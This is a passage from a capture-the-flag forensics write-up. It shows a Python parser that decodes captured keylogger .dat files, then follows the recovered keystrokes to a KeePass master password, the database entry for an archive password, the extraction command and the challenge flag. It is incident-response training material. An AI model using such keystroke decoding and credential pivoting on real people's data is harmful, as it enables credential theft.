                            parsed_text += " "
                        elif key_name == "enter":
                            parsed_text += "\n"
                        elif key_name == "backspace":
                            parsed_text = parsed_text[:-1]
                        elif key_name == "tab":
                            parsed_text += " [TAB] "
                        elif "alt" in key_name:
                            parsed_text += "\n[ALT]\n"
                        elif "ctrl" in key_name:
                            parsed_text += " [CTRL] "
                        elif "cmd" in key_name:
                            parsed_text += " [WIN] "
                        elif "shift" in key_name or "caps_lock" in key_name:
                            pass
                        else:
                            parsed_text += f" [{key_name.upper()}] "
                    else:
                        parsed_text += key_part
                        
                except Exception as e:
                    continue

    return parsed_text

if __name__ == "__main__":
    search_pattern = "./*.dat"
    dat_files = glob.glob(search_pattern)
    
    print("[*] Parsing data:")

    for file_path in dat_files:
            file_name = os.path.basename(file_path)
            print(f"Result from: {file_name}")
            result = parse_keylog(file_path)
            print(result)
```

For the 3 readable files (`hr01.dat`, `qa01.dat`, and `it01.dat`), I copied them out and ran the parser, but nothing too exciting turned up:

![](/images/posts/stay-hydrated/pic18.png)

So I used the exact same `rehydrate` technique from earlier to recover `dev01.dat` and `dev02.dat`:

![](/images/posts/stay-hydrated/pic19.png)

This time, the output looked much more interesting:

![](/images/posts/stay-hydrated/pic20.png)

#### Keepass
From the `keepass` context, `ED6zY3HDy1CLR` isn't the archive password itself, it's the master password for KeePass.

Checking back in `D.E01`, there are several `.kdbx` databases inside `Password Mangager`. After testing them, this master password unlocked `Dev.kdbx`:

![](/images/posts/stay-hydrated/pic21.png)

Inside `Dev.kdbx`, there's one entry:

![](/images/posts/stay-hydrated/pic22.png)

```text
Title: Starline
Password: cydbF8oGVU2dgXAamqFD
```

And that's the password for the `.7z` archive we recovered earlier:

```bash
7z x StarlineTicketing_Release_1.0.0.7z -o"./test" -pcydbF8oGVU2dgXAamqFD
```

Running `cat` on the project's `.env` file gives us part 2 of the flag:

![](/images/posts/stay-hydrated/pic23.png)

Meanwhile, repeating the same recovery process on the other `StarlineTicketing_Release_1.0.0.7z` record (the `240726` one), its `.env` file contains the full flag:

![](/images/posts/stay-hydrated/pic24.png)

### 2. Flag
* The flag is: `HTB{d4t@_d3dupl1c4t10n_1s_sup3r_und3rRat3d}`.

![](/images/posts/stay-hydrated/solve.png)
